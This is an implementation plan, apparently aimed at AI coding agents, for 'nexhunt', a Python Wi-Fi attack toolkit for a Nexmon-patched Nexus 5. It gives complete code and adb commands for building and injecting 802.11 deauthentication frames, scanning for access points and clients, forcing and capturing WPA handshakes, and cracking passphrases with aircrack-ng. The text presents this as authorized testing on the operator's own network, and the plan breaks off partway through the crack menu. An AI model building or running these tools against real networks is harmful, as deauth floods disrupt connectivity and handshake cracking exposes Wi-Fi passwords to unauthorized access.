# nexhunt Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Build `nexhunt`, a single-file Python Wi-Fi toolkit for the Nexus 5 that talks to the Nexmon BCM4339 interface via raw sockets (bypassing the broken aircrack `osdep` layer), providing menu-driven scan / handshake-capture / deauth / crack.

**Architecture:** One importable `python3` file (`nexhunt.py`). Pure functions (chanspec, frame builder, tshark parsers, EAPOL check) are unit-tested off-device with `unittest`. Device-touching code (radio control via `nexutil`, capture via `tcpdump`, injection via raw `AF_PACKET`, crack via `aircrack-ng`) is verified with on-device smoke tests over `adb`. Interactive menu under `if __name__ == "__main__"`.

**Tech Stack:** Python 3 standard library only (`socket`, `struct`, `subprocess`, `unittest`) — no pip installs. On-device: `nexutil`, `tcpdump`, `editcap`, `tshark`, `aircrack-ng` (all present in chroot / on Android side).

**Environment constants (used throughout):**
- adb serial: `039f0baf437dda8f`
- chroot: `/data/local/nhsystem/kali-armhf`
- chroot PATH: `/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`
- nexutil: `/system/xbin/nexutil` (reachable in chroot via `/system` bind mount)
- Dev dir (Mac): `/Users/cypher/Documents/GitHub/sandbox/nexhunt/`
- Deploy target: chroot `/usr/local/bin/nexhunt`; backup `/sdcard/nethunter/nexhunt.py`

**Note on version control:** The sandbox is not a git repo and commits are not requested. "Checkpoint" steps mean: save the file and run the full off-device suite green. (If git is wanted later, `git init` in the dev dir and convert checkpoints to commits.)

---

## File structure

- Create: `nexhunt/nexhunt.py` — the tool (all six modules as sections in one file).
- Create: `nexhunt/test_nexhunt.py` — off-device `unittest` suite for pure functions.
- Create: `nexhunt/deploy.sh` — push `nexhunt.py` to chroot + `/sdcard` backup, chmod, verify md5.

The pure functions live at module top-level so `import nexhunt` works without touching hardware. All device I/O is inside functions; the interactive entry point is guarded by `if __name__ == "__main__"`.

---

## Task 1: Project skeleton + `chanspec`

**Files:**
- Create: `nexhunt/nexhunt.py`
- Create: `nexhunt/test_nexhunt.py`

- [ ] **Step 1: Write the failing test**

In `nexhunt/test_nexhunt.py`:

```python
import unittest
import nexhunt


class TestChanspec(unittest.TestCase):
    def test_channel_1(self):
        self.assertEqual(nexhunt.chanspec(1), 0x1001)

    def test_channel_6(self):
        self.assertEqual(nexhunt.chanspec(6), 0x1006)

    def test_channel_11(self):
        self.assertEqual(nexhunt.chanspec(11), 0x100b)

    def test_rejects_out_of_range_low(self):
        with self.assertRaises(ValueError):
            nexhunt.chanspec(0)

    def test_rejects_out_of_range_high(self):
        with self.assertRaises(ValueError):
            nexhunt.chanspec(15)


if __name__ == "__main__":
    unittest.main()
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cd /Users/cypher/Documents/GitHub/sandbox/nexhunt && python3 -m unittest test_nexhunt -v`
Expected: FAIL — `ModuleNotFoundError: No module named 'nexhunt'` (file doesn't exist yet).

- [ ] **Step 3: Write minimal implementation**

In `nexhunt/nexhunt.py`:

```python
#!/usr/bin/env python3
"""nexhunt - Nexmon-native Wi-Fi toolkit for Nexus 5 (BCM4339).

Bypasses aircrack osdep (which fails SIOCSIWMODE on this driver) by using
raw AF_PACKET sockets for capture/injection and nexutil for radio control.
Run inside the Kali chroot as root.
"""

# ------------------------- radio: constants -------------------------

def chanspec(channel):
    """2.4GHz 20MHz chanspec for a channel (1-14). Verified: ch1=0x1001."""
    if not 1 <= channel <= 14:
        raise ValueError("channel must be 1-14 (2.4GHz)")
    return 0x1000 + channel
```

- [ ] **Step 4: Run test to verify it passes**

Run: `cd /Users/cypher/Documents/GitHub/sandbox/nexhunt && python3 -m unittest test_nexhunt -v`
Expected: PASS — 5 tests OK.

- [ ] **Step 5: Checkpoint**

Files saved; full suite green.

---

## Task 2: Deauth frame builder

**Files:**
- Modify: `nexhunt/nexhunt.py` (add `mac_to_bytes`, `build_deauth`)
- Modify: `nexhunt/test_nexhunt.py` (add `TestDeauthFrame`)

- [ ] **Step 1: Write the failing test**

Add to `test_nexhunt.py`:

```python
class TestDeauthFrame(unittest.TestCase):
    def test_broadcast_deauth_bytes_exact(self):
        frame = nexhunt.build_deauth("94:6a:77:49:d5:65")
        expected = bytes.fromhex(
            "0000080000000000"      # radiotap: ver0 pad0 len8 present0
            "c000"                  # frame control: deauth
            "0000"                  # duration
            "ffffffffffff"          # addr1 receiver = broadcast
            "946a7749d565"          # addr2 source = AP
            "946a7749d565"          # addr3 bssid = AP
            "0000"                  # seq
            "0700"                  # reason 7
        )
        self.assertEqual(frame, expected)
        self.assertEqual(len(frame), 34)

    def test_targeted_client_receiver(self):
        frame = nexhunt.build_deauth("94:6a:77:49:d5:65", "aa:bb:cc:dd:ee:ff")
        # addr1 (bytes 10-16) must be the client
        self.assertEqual(frame[10:16], bytes.fromhex("aabbccddeeff"))
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cd /Users/cypher/Documents/GitHub/sandbox/nexhunt && python3 -m unittest test_nexhunt -v`
Expected: FAIL — `AttributeError: module 'nexhunt' has no attribute 'build_deauth'`.

- [ ] **Step 3: Write minimal implementation**

Add to `nexhunt.py` after `chanspec`:

```python
import struct

RADIOTAP = struct.pack("<BBHI", 0, 0, 8, 0)  # version, pad, len=8, present=0
BROADCAST = "ff:ff:ff:ff:ff:ff"


def mac_to_bytes(mac):
    """'94:6a:77:49:d5:65' -> 6 raw bytes."""
    return bytes.fromhex(mac.replace(":", ""))


def build_deauth(bssid, client=BROADCAST, reason=7):
    """Radiotap + 802.11 deauth. addr1=receiver(client), addr2/3=AP(bssid)."""
    fc = b"\xc0\x00"      # type=mgmt, subtype=deauth(12)
    dur = b"\x00\x00"
    seq = b"\x00\x00"
    return (RADIOTAP + fc + dur
            + mac_to_bytes(client)
            + mac_to_bytes(bssid)
            + mac_to_bytes(bssid)
            + seq + struct.pack("<H", reason))
```

- [ ] **Step 4: Run test to verify it passes**

Run: `cd /Users/cypher/Documents/GitHub/sandbox/nexhunt && python3 -m unittest test_nexhunt -v`
Expected: PASS — 7 tests OK.

- [ ] **Step 5: Checkpoint**

Files saved; full suite green.

---

## Task 3: tshark parsers (APs + clients)

The scan pipeline runs `tshark` with fixed `-T fields` and pipes tab-separated lines to these pure parsers.

**Files:**
- Modify: `nexhunt/nexhunt.py` (add `decode_ssid`, `parse_aps`, `parse_clients`)
- Modify: `nexhunt/test_nexhunt.py` (add `TestParsers`)

- [ ] **Step 1: Write the failing test**

Add to `test_nexhunt.py`:

```python
class TestParsers(unittest.TestCase):
    # Beacon line fields: bssid \t ssid_hex \t channel \t signal \t privacy \t rsn_version
    BEACON_LINES = [
        "94:6a:77:49:d5:65\t7468616e6f73\t1\t-30\t1\t1",
        "94:6a:77:49:d5:65\t7468616e6f73\t1\t-31\t1\t1",   # dup, weaker signal
        "1c:8b:76:1e:39:5e\t\t6\t-79\t1\t",                # hidden, no rsn
    ]

    def test_parse_aps_dedupes_and_decodes(self):
        aps = nexhunt.parse_aps(self.BEACON_LINES)
        self.assertEqual(len(aps), 2)
        thanos = aps["94:6a:77:49:d5:65"]
        self.assertEqual(thanos["ssid"], "thanos")
        self.assertEqual(thanos["channel"], 1)
        self.assertEqual(thanos["signal"], -30)   # strongest kept
        self.assertEqual(thanos["enc"], "WPA2")

    def test_parse_aps_hidden_and_open_enc(self):
        aps = nexhunt.parse_aps(self.BEACON_LINES)
        hidden = aps["1c:8b:76:1e:39:5e"]
        self.assertEqual(hidden["ssid"], "<hidden>")
        self.assertEqual(hidden["enc"], "WEP")   # privacy set, no rsn

    # Data-frame line fields: bssid \t sa \t da
    DATA_LINES = [
        "94:6a:77:49:d5:65\taa:bb:cc:dd:ee:ff\t94:6a:77:49:d5:65",  # client->AP
        "94:6a:77:49:d5:65\t94:6a:77:49:d5:65\taa:bb:cc:dd:ee:ff",  # AP->client
        "94:6a:77:49:d5:65\tff:ff:ff:ff:ff:ff\t94:6a:77:49:d5:65",  # broadcast, ignore
    ]

    def test_parse_clients_extracts_unique_stations(self):
        clients = nexhunt.parse_clients(self.DATA_LINES)
        self.assertEqual(clients["94:6a:77:49:d5:65"], {"aa:bb:cc:dd:ee:ff"})
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cd /Users/cypher/Documents/GitHub/sandbox/nexhunt && python3 -m unittest test_nexhunt -v`
Expected: FAIL — `AttributeError: module 'nexhunt' has no attribute 'parse_aps'`.

- [ ] **Step 3: Write minimal implementation**

Add to `nexhunt.py`:

```python
def decode_ssid(ssid_hex):
    """Hex SSID from tshark -> text; empty -> <hidden>."""
    if not ssid_hex:
        return "<hidden>"
    try:
        return bytes.fromhex(ssid_hex).decode("utf-8", "replace")
    except ValueError:
        return "<hidden>"


def _enc_label(privacy, rsn_version):
    if rsn_version:
        return "WPA2"
    if privacy == "1":
        return "WEP"
    return "Open"


def parse_aps(lines):
    """Beacon field-lines -> {bssid: {ssid, channel, signal, enc}}.
    Keeps the strongest-signal sighting per BSSID."""
    aps = {}
    for line in lines:
        parts = line.rstrip("\n").split("\t")
        if len(parts) < 6:
            parts += [""] * (6 - len(parts))
        bssid, ssid_hex, chan, sig, privacy, rsn = parts[:6]
        if not bssid:
            continue
        try:
            signal = int(sig) if sig else -100
        except ValueError:
            signal = -100
        try:
            channel = int(chan) if chan else 0
        except ValueError:
            channel = 0
        prev = aps.get(bssid)
        if prev is None or signal > prev["signal"]:
            aps[bssid] = {
                "bssid": bssid,
                "ssid": decode_ssid(ssid_hex),
                "channel": channel,
                "signal": signal,
                "enc": _enc_label(privacy, rsn),
            }
    return aps


def _is_station(mac, bssid):
    return (mac and mac != bssid
            and not mac.startswith("ff:ff:ff")
            and not mac.startswith("01:00:5e")
            and not mac.startswith("33:33"))


def parse_clients(lines):
    """Data-frame field-lines -> {bssid: set(client_macs)}."""
    clients = {}
    for line in lines:
        parts = line.rstrip("\n").split("\t")
        if len(parts) < 3:
            continue
        bssid, sa, da = parts[:3]
        if not bssid:
            continue
        for mac in (sa, da):
            if _is_station(mac, bssid):
                clients.setdefault(bssid, set()).add(mac)
    return clients
```

- [ ] **Step 4: Run test to verify it passes**

Run: `cd /Users/cypher/Documents/GitHub/sandbox/nexhunt && python3 -m unittest test_nexhunt -v`
Expected: PASS — 11 tests OK.

- [ ] **Step 5: Checkpoint**

Files saved; full suite green.

---

## Task 4: EAPOL completeness check

**Files:**
- Modify: `nexhunt/nexhunt.py` (add `parse_eapol_msgnrs`, `eapol_complete`)
- Modify: `nexhunt/test_nexhunt.py` (add `TestEapol`)

- [ ] **Step 1: Write the failing test**

Add to `test_nexhunt.py`:

```python
class TestEapol(unittest.TestCase):
    def test_parse_msgnrs_per_bssid(self):
        # lines: bssid \t msgnr
        lines = [
            "94:6a:77:49:d5:65\t1",
            "94:6a:77:49:d5:65\t2",
            "94:6a:77:49:d5:65\t2",
        ]
        got = nexhunt.parse_eapol_msgnrs(lines)
        self.assertEqual(got["94:6a:77:49:d5:65"], {1, 2})

    def test_complete_requires_m2_plus_anonce(self):
        self.assertTrue(nexhunt.eapol_complete({1, 2}))
        self.assertTrue(nexhunt.eapol_complete({2, 3}))
        self.assertTrue(nexhunt.eapol_complete({1, 2, 3, 4}))

    def test_incomplete(self):
        self.assertFalse(nexhunt.eapol_complete({1}))
        self.assertFalse(nexhunt.eapol_complete({1, 4}))
        self.assertFalse(nexhunt.eapol_complete(set()))
```

- [ ] **Step 2: Run test to verify it fails**

Run: `cd /Users/cypher/Documents/GitHub/sandbox/nexhunt && python3 -m unittest test_nexhunt -v`
Expected: FAIL — `AttributeError: ... 'parse_eapol_msgnrs'`.

- [ ] **Step 3: Write minimal implementation**

Add to `nexhunt.py`:

```python
def parse_eapol_msgnrs(lines):
    """EAPOL field-lines (bssid \\t msgnr) -> {bssid: set(int msgnr)}."""
    out = {}
    for line in lines:
        parts = line.rstrip("\n").split("\t")
        if len(parts) < 2 or not parts[0] or not parts[1]:
            continue
        try:
            n = int(parts[1])
        except ValueError:
            continue
        out.setdefault(parts[0], set()).add(n)
    return out


def eapol_complete(msgnrs):
    """Crackable WPA handshake needs M2 (SNonce+MIC) plus an ANonce (M1 or M3)."""
    return 2 in msgnrs and (1 in msgnrs or 3 in msgnrs)
```

- [ ] **Step 4: Run test to verify it passes**

Run: `cd /Users/cypher/Documents/GitHub/sandbox/nexhunt && python3 -m unittest test_nexhunt -v`
Expected: PASS — 15 tests OK.

- [ ] **Step 5: Checkpoint**

Files saved; full suite green.

---

## Task 5: radio module (nexutil control) + on-device smoke test

Device-touching. Not unit-tested; verified over adb.

**Files:**
- Modify: `nexhunt/nexhunt.py` (add `run`, `NEXUTIL`, radio functions)

- [ ] **Step 1: Implement radio functions**

Add to `nexhunt.py`:

```python
import subprocess
import time

NEXUTIL = "/system/xbin/nexutil"


def run(cmd, timeout=30):
    """Run a shell command list, return (rc, stdout+stderr). Never raises."""
    try:
        p = subprocess.run(cmd, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=timeout)
        return p.returncode, p.stdout.decode("utf-8", "replace")
    except subprocess.TimeoutExpired:
        return 124, ""


def _nex(*args):
    return run([NEXUTIL, *args])


def set_channel(channel):
    """Set 2.4GHz channel via chanspec BEFORE enabling monitor."""
    cs = "0x%x" % chanspec(channel)
    _nex("-s0x1001", "-v" + cs)   # -s/-v raw chanspec is what this build honors


def monitor_on():
    _nex("-m2")


def monitor_off():
    _nex("-m0")


def monitor_state():
    rc, out = _nex("-m")
    return "2" if "monitor: 2" in out else "0"


def restore_wifi(verbose=True):
    """Thorough reset: a plain wifi toggle leaves a dead data path."""
    monitor_off()
    run(["svc", "wifi", "disable"])
    time.sleep(2)
    run(["ip", "link", "set", "wlan0", "down"])
    monitor_off()
    time.sleep(1)
    run(["svc", "wifi", "enable"])
    for _ in range(15):
        time.sleep(2)
        rc, _o = run(["ping", "-c1", "-W2", "8.8.8.8"])
        if rc == 0:
            if verbose:
                print("[+] wifi restored")
            return True
    if verbose:
        print("[!] wifi still reconnecting")
    return False
```

- [ ] **Step 2: Deploy current file and smoke-test radio on device**

Push and exercise (channel set + monitor toggle + restore):

```bash
adb -s 039f0baf437dda8f exec-in "su -c 'cat > /data/local/nhsystem/kali-armhf/usr/local/bin/nexhunt; chmod 755 /data/local/nhsystem/kali-armhf/usr/local/bin/nexhunt'" < /Users/cypher/Documents/GitHub/sandbox/nexhunt/nexhunt.py
adb -s 039f0baf437dda8f shell "su -c 'chroot /data/local/nhsystem/kali-armhf /bin/bash -c \"export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; python3 -c \\\"import sys; sys.path.insert(0,\\\\\\\"/usr/local/bin\\\\\\\"); import importlib.util; s=importlib.util.spec_from_file_location(\\\\\\\"n\\\\\\\",\\\\\\\"/usr/local/bin/nexhunt\\\\\\\"); m=importlib.util.module_from_spec(s); s.loader.exec_module(m); m.set_channel(1); m.monitor_on(); print(\\\\\\\"mon=\\\\\\\"+m.monitor_state()); m.monitor_off()\\\"\"'"
```

Expected: prints `mon=2` (monitor engaged). `__nex_driver_io: error` lines are harmless noise.

- [ ] **Step 3: Restore wifi after smoke test**

```bash
adb -s 039f0baf437dda8f shell "su -c '/system/xbin/nexutil -m0; svc wifi disable; sleep 2; svc wifi enable'"
```

Expected: wifi returns within ~15s (verify with a ping).

- [ ] **Step 4: Checkpoint**

Off-device suite still green (`python3 -m unittest test_nexhunt -v`); radio verified on device.

---

## Task 6: inject module + on-device injection smoke test

**Files:**
- Modify: `nexhunt/nexhunt.py` (add `deauth`)

- [ ] **Step 1: Implement injection**

Add to `nexhunt.py`:

```python
import socket


def deauth(bssid, client=BROADCAST, count=64, iface="wlan0"):
    """Send `count` deauth frames via raw AF_PACKET (bypasses osdep).
    Returns number of frames sent. Caller must have monitor mode + channel set."""
    frame = build_deauth(bssid, client)
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, 0)
    try:
        s.bind((iface, 0))
        sent = 0
        for _ in range(count):
            s.send(frame)
            sent += 1
        return sent
    finally:
        s.close()
```

- [ ] **Step 2: On-device injection smoke test (own AP, verified on-air)**

This mirrors the proven feasibility test: inject while capturing, count our frames on-air.

```bash
adb -s 039f0baf437dda8f shell "su -c '/system/xbin/nexutil -m2; /system/xbin/nexutil -s0x1001 -v0x1001'"
adb -s 039f0baf437dda8f shell "su -c 'chroot /data/local/nhsystem/kali-armhf /bin/bash -c \"export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; tcpdump -i wlan0 -Z root -w /tmp/t.pcap >/dev/null 2>&1 & TP=\\\$!; sleep 1; python3 -c \\\"import importlib.util as u; s=u.spec_from_file_location(\\\\\\\"n\\\\\\\",\\\\\\\"/usr/local/bin/nexhunt\\\\\\\"); m=u.module_from_spec(s); s.loader.exec_module(m); print(m.deauth(\\\\\\\"94:6a:77:49:d5:65\\\\\\\", count=100))\\\"; sleep 1; kill \\\$TP; editcap -T ieee-802-11-radiotap /tmp/t.pcap /tmp/trt.pcap; tshark -r /tmp/trt.pcap -Y \\\"wlan.fc.type_subtype==12 && wlan.sa==94:6a:77:49:d5:65\\\" 2>/dev/null | wc -l\"'"
```

Expected: prints `100` (frames injected), then a nonzero count of deauth frames captured on-air.

- [ ] **Step 3: Restore wifi**

```bash
adb -s 039f0baf437dda8f shell "su -c '/system/xbin/nexutil -m0; svc wifi disable; sleep 2; svc wifi enable'"
```

- [ ] **Step 4: Checkpoint**

Off-device suite green; injection verified on-air.

---

## Task 7: capture module (scan pipeline)

**Files:**
- Modify: `nexhunt/nexhunt.py` (add `TSHARK_AP_FIELDS`, `TSHARK_CLIENT_FIELDS`, `grab`, `scan`)

- [ ] **Step 1: Implement capture + scan**

Add to `nexhunt.py`:

```python
import os
import tempfile

TSHARK_AP_FIELDS = [
    "-e", "wlan.bssid", "-e", "wlan.ssid", "-e", "wlan.ds.current_channel",
    "-e", "radiotap.dbm_antsignal", "-e", "wlan.fixed.capabilities.privacy",
    "-e", "wlan.rsn.version",
]
TSHARK_CLIENT_FIELDS = ["-e", "wlan.bssid", "-e", "wlan.sa", "-e", "wlan.da"]


def _tshark(pcap, display_filter, fields):
    rc, out = run(["tshark", "-r", pcap, "-Y", display_filter,
                   "-T", "fields", *fields], timeout=60)
    return [ln for ln in out.splitlines() if ln.strip()]


def grab(channel, dwell, scratch):
    """Capture `dwell` seconds on `channel`; return path to radiotap pcap."""
    set_channel(channel)
    raw = os.path.join(scratch, "cap.pcap")
    rt = os.path.join(scratch, "cap_rt.pcap")
    run(["timeout", str(dwell), "tcpdump", "-i", "wlan0", "-Z", "root",
         "-w", raw], timeout=dwell + 10)
    run(["editcap", "-T", "ieee-802-11-radiotap", raw, rt])
    return rt


def scan(channels=range(1, 12), dwell=3):
    """Hop channels, return (aps_dict, clients_dict). Requires monitor on."""
    all_ap_lines, all_client_lines = [], []
    scratch = tempfile.mkdtemp(prefix="nexhunt_")
    try:
        for ch in channels:
            rt = grab(ch, dwell, scratch)
            all_ap_lines += _tshark(rt, "wlan.fc.type_subtype==0x0008",
                                    TSHARK_AP_FIELDS)
            all_client_lines += _tshark(rt, "wlan.fc.type==2",
                                        TSHARK_CLIENT_FIELDS)
    finally:
        run(["rm", "-rf", scratch])
    return parse_aps(all_ap_lines), parse_clients(all_client_lines)
```

- [ ] **Step 2: On-device scan smoke test**

```bash
adb -s 039f0baf437dda8f shell "su -c '/system/xbin/nexutil -m2'"
adb -s 039f0baf437dda8f shell "su -c 'chroot /data/local/nhsystem/kali-armhf /bin/bash -c \"export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; python3 -c \\\"import importlib.util as u; s=u.spec_from_file_location(\\\\\\\"n\\\\\\\",\\\\\\\"/usr/local/bin/nexhunt\\\\\\\"); m=u.module_from_spec(s); s.loader.exec_module(m); a,c=m.scan(range(1,4),2); print(len(a),\\\\\\\"APs\\\\\\\"); [print(v[\\\\\\\"ssid\\\\\\\"],v[\\\\\\\"channel\\\\\\\"],v[\\\\\\\"enc\\\\\\\"]) for v in list(a.values())[:5]]\\\"\"'"
```
(Deploy the updated file first with the exec-in command from Task 5 Step 2.)

Expected: prints an AP count > 0 and a few SSID/channel/enc rows, including `thanos lives forever 1 WPA2`.

- [ ] **Step 3: Restore wifi**

```bash
adb -s 039f0baf437dda8f shell "su -c '/system/xbin/nexutil -m0; svc wifi disable; sleep 2; svc wifi enable'"
```

- [ ] **Step 4: Checkpoint**

Off-device suite green; scan verified on device.

---

## Task 8: handshake capture flow

**Files:**
- Modify: `nexhunt/nexhunt.py` (add `capture_handshake`)

- [ ] **Step 1: Implement handshake capture**

Add to `nexhunt.py`:

```python
HANDSHAKE_DIR = "/root/handshakes"


def _safe_name(ssid):
    return "".join(c if c.isalnum() else "_" for c in ssid)[:24] or "hidden"


def capture_handshake(ap, client=BROADCAST, timeout_s=60, deauth_burst=30):
    """Set channel, capture, deauth to force reconnect, poll for a complete
    4-way. Returns saved pcap path on success, else None. `ap` is a parse_aps
    record (needs bssid, channel, ssid)."""
    run(["mkdir", "-p", HANDSHAKE_DIR])
    scratch = tempfile.mkdtemp(prefix="nexhunt_hs_")
    raw = os.path.join(scratch, "hs.pcap")
    set_channel(ap["channel"])
    proc = subprocess.Popen(["tcpdump", "-i", "wlan0", "-Z", "root", "-w", raw],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        time.sleep(1)
        deauth(ap["bssid"], client, count=deauth_burst)
        deadline = time.time() + timeout_s
        while time.time() < deadline:
            time.sleep(3)
            rt = os.path.join(scratch, "hs_rt.pcap")
            run(["editcap", "-T", "ieee-802-11-radiotap", raw, rt])
            lines = _tshark(rt, "eapol",
                            ["-e", "wlan.bssid", "-e",
                             "wlan_rsna_eapol.keydes.msgnr"])
            msgnrs = parse_eapol_msgnrs(lines).get(ap["bssid"], set())
            if eapol_complete(msgnrs):
                out = os.path.join(HANDSHAKE_DIR,
                                   "%s_%s.pcap" % (_safe_name(ap["ssid"]),
                                                   int(time.time())))
                run(["editcap", "-T", "ieee-802-11-radiotap", raw, out])
                return out
        return None
    finally:
        proc.terminate()
        run(["rm", "-rf", scratch])
```

Note: `int(time.time())` runs on-device (allowed there); only workflow scripts forbid time calls.

- [ ] **Step 2: On-device handshake smoke test (own AP)**

Deploy updated file, then (this deauths your own AP briefly to force a reconnect):

```bash
adb -s 039f0baf437dda8f shell "su -c '/system/xbin/nexutil -m2'"
adb -s 039f0baf437dda8f shell "su -c 'chroot /data/local/nhsystem/kali-armhf /bin/bash -c \"export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; python3 -c \\\"import importlib.util as u; s=u.spec_from_file_location(\\\\\\\"n\\\\\\\",\\\\\\\"/usr/local/bin/nexhunt\\\\\\\"); m=u.module_from_spec(s); s.loader.exec_module(m); ap={\\\\\\\"bssid\\\\\\\":\\\\\\\"94:6a:77:49:d5:65\\\\\\\",\\\\\\\"channel\\\\\\\":1,\\\\\\\"ssid\\\\\\\":\\\\\\\"thanos\\\\\\\"}; print(m.capture_handshake(ap, timeout_s=45))\\\"\"'"
```

Expected: prints a path like `/root/handshakes/thanos_1754...pcap` if a client reconnects during the window, else `None` (retry, or reconnect a device to the AP during capture). A `None` here is acceptable if no client is on the AP — it's a capture window, not a code failure.

- [ ] **Step 3: Restore wifi**

```bash
adb -s 039f0baf437dda8f shell "su -c '/system/xbin/nexutil -m0; svc wifi disable; sleep 2; svc wifi enable'"
```

- [ ] **Step 4: Checkpoint**

Off-device suite green; handshake path verified (captured or clean `None`).

---

## Task 9: crack module

**Files:**
- Modify: `nexhunt/nexhunt.py` (add `crack`)

- [ ] **Step 1: Implement crack**

Add to `nexhunt.py`:

```python
def crack(pcap, wordlist):
    """Run aircrack-ng against pcap+wordlist. Returns the key string if found,
    else None. Streams aircrack output to the terminal."""
    if not os.path.exists(pcap):
        print("[!] no such capture: %s" % pcap)
        return None
    if not os.path.exists(wordlist):
        print("[!] no such wordlist: %s" % wordlist)
        return None
    proc = subprocess.Popen(["aircrack-ng", pcap, "-w", wordlist],
                            stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    key = None
    for raw in proc.stdout:
        line = raw.decode("utf-8", "replace")
        print(line, end="")
        if "KEY FOUND" in line:
            # aircrack prints: KEY FOUND! [ passphrase ]
            start = line.find("[")
            end = line.find("]")
            if start != -1 and end != -1:
                key = line[start + 1:end].strip()
    proc.wait()
    return key
```

- [ ] **Step 2: On-device crack smoke test**

Create a tiny wordlist containing the AP's known passphrase plus decoys, run against a captured handshake pcap from Task 8 (skip if Task 8 produced `None`):

```bash
adb -s 039f0baf437dda8f shell "su -c 'chroot /data/local/nhsystem/kali-armhf /bin/bash -c \"printf \\\"wrongpass\\\\nYOUR_TEST_PASSPHRASE\\\\nother\\\\n\\\" > /root/wl.txt; export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; python3 -c \\\"import importlib.util as u,glob; s=u.spec_from_file_location(\\\\\\\"n\\\\\\\",\\\\\\\"/usr/local/bin/nexhunt\\\\\\\"); m=u.module_from_spec(s); s.loader.exec_module(m); p=sorted(glob.glob(\\\\\\\"/root/handshakes/*.pcap\\\\\\\"))[-1]; print(\\\\\\\"RESULT:\\\\\\\", m.crack(p,\\\\\\\"/root/wl.txt\\\\\\\"))\\\"\"'"
```

Replace `YOUR_TEST_PASSPHRASE` with the test AP's real passphrase (operator's own network).
Expected: aircrack output ending in `KEY FOUND! [ <passphrase> ]` and `RESULT: <passphrase>`.

- [ ] **Step 3: Checkpoint**

Off-device suite green; crack parsing verified (or noted skipped if no handshake captured).

---

## Task 10: preflight, safety, UI menus, entry point

**Files:**
- Modify: `nexhunt/nexhunt.py` (add `preflight`, `banner`, `ui_*`, `main`, `__main__` guard, `selftest`)

- [ ] **Step 1: Implement preflight + safety + menus + main**

Add to `nexhunt.py`:

```python
import atexit
import shutil
import sys

REQUIRED_TOOLS = ["tcpdump", "editcap", "tshark", "aircrack-ng"]


def preflight():
    """Return list of problems; empty means good to go."""
    problems = []
    if os.geteuid() != 0:
        problems.append("must run as root")
    if not os.path.exists(NEXUTIL):
        problems.append("nexutil not found at %s (is /system mounted?)" % NEXUTIL)
    for t in REQUIRED_TOOLS:
        if shutil.which(t) is None:
            problems.append("missing tool: %s" % t)
    st = os.statvfs("/")
    free_mb = st.f_bavail * st.f_frsize // (1024 * 1024)
    if free_mb < 50:
        problems.append("low disk: %d MB free" % free_mb)
    return problems


def storage_ok():
    rc, _ = run(["ls", "/sdcard/DCIM"])
    return rc == 0


def on_exit():
    print("\n[*] restoring wifi...")
    restore_wifi()
    if not storage_ok():
        print("[!] storage FUSE down. Fix: setprop ctl.restart vold")


def banner():
    print("=" * 48)
    print(" nexhunt - Nexmon Wi-Fi toolkit (wlan0/BCM4339)")
    print(" For networks you OWN or are authorized to test.")
    print("=" * 48)


def _menu(title, options):
    """options: list of (label, callable). Returns after callable, loops."""
    while True:
        print("\n-- %s --" % title)
        for i, (label, _fn) in enumerate(options, 1):
            print("  %d) %s" % (i, label))
        print("  0) Back")
        choice = input("> ").strip()
        if choice == "0":
            return
        try:
            idx = int(choice) - 1
            if 0 <= idx < len(options):
                options[idx][1]()
        except (ValueError, IndexError):
            print("[!] pick a number from the list")


class Session:
    def __init__(self):
        self.aps = {}
        self.clients = {}

    def do_scan(self):
        monitor_on()
        print("[*] scanning ch 1-11 ...")
        self.aps, self.clients = scan()
        print("[+] %d APs, %d with clients" % (len(self.aps), len(self.clients)))

    def _ap_list(self):
        return sorted(self.aps.values(), key=lambda a: a["signal"], reverse=True)

    def do_targets(self):
        if not self.aps:
            print("[!] run a scan first")
            return
        rows = self._ap_list()
        print("\n  #  SSID                  CH  PWR  ENC")
        for i, a in enumerate(rows, 1):
            print("  %-2d %-20s %3d %4d  %s"
                  % (i, a["ssid"][:20], a["channel"], a["signal"], a["enc"]))
        sel = input("target #> ").strip()
        try:
            ap = rows[int(sel) - 1]
        except (ValueError, IndexError):
            print("[!] invalid")
            return
        self._target_menu(ap)

    def _clients_of(self, ap):
        return sorted(self.clients.get(ap["bssid"], set()))

    def _target_menu(self, ap):
        def cap():
            cl = self._pick_client(ap)
            monitor_on()
            path = capture_handshake(ap, cl or BROADCAST)
            print("[+] saved %s" % path if path else "[!] no handshake, retry")

        def deauth_action():
            cl = self._pick_client(ap)
            tgt = cl or BROADCAST
            print("Deauth %s / client %s" % (ap["ssid"], tgt))
            if input("confirm (y/N)> ").strip().lower() != "y":
                return
            monitor_on()
            n = deauth(ap["bssid"], tgt, count=128)
            print("[+] sent %d deauth frames" % n)

        def show_clients():
            cs = self._clients_of(ap)
            print("clients:", ", ".join(cs) if cs else "(none seen)")

        _menu("%s  %s  ch%d" % (ap["ssid"], ap["bssid"], ap["channel"]),
              [("Capture handshake", cap),
               ("Deauth", deauth_action),
               ("Show clients", show_clients)])

    def _pick_client(self, ap):
        cs = self._clients_of(ap)
        if not cs:
            return None
        print("  0) all clients (broadcast)")
        for i, c in enumerate(cs, 1):
            print("  %d) %s" % (i, c))
        sel = input("client #> ").strip()
        if sel == "0" or not sel:
            return None
        try:
            return cs[int(sel) - 1]
        except (ValueError, IndexError):
            return None

    def do_crack(self):
        run(["mkdir", "-p", HANDSHAKE_DIR])
        rc, out = run(["ls", HANDSHAKE_DIR])
        pcaps = [f for f in out.split() if f.endswith(".pcap")]
        if not pcaps:
            print("[!] no captures in %s" % HANDSHAKE_DIR)
            return
        for i, f in enumerate(pcaps, 1):
            print("  %d) %s" % (i, f))
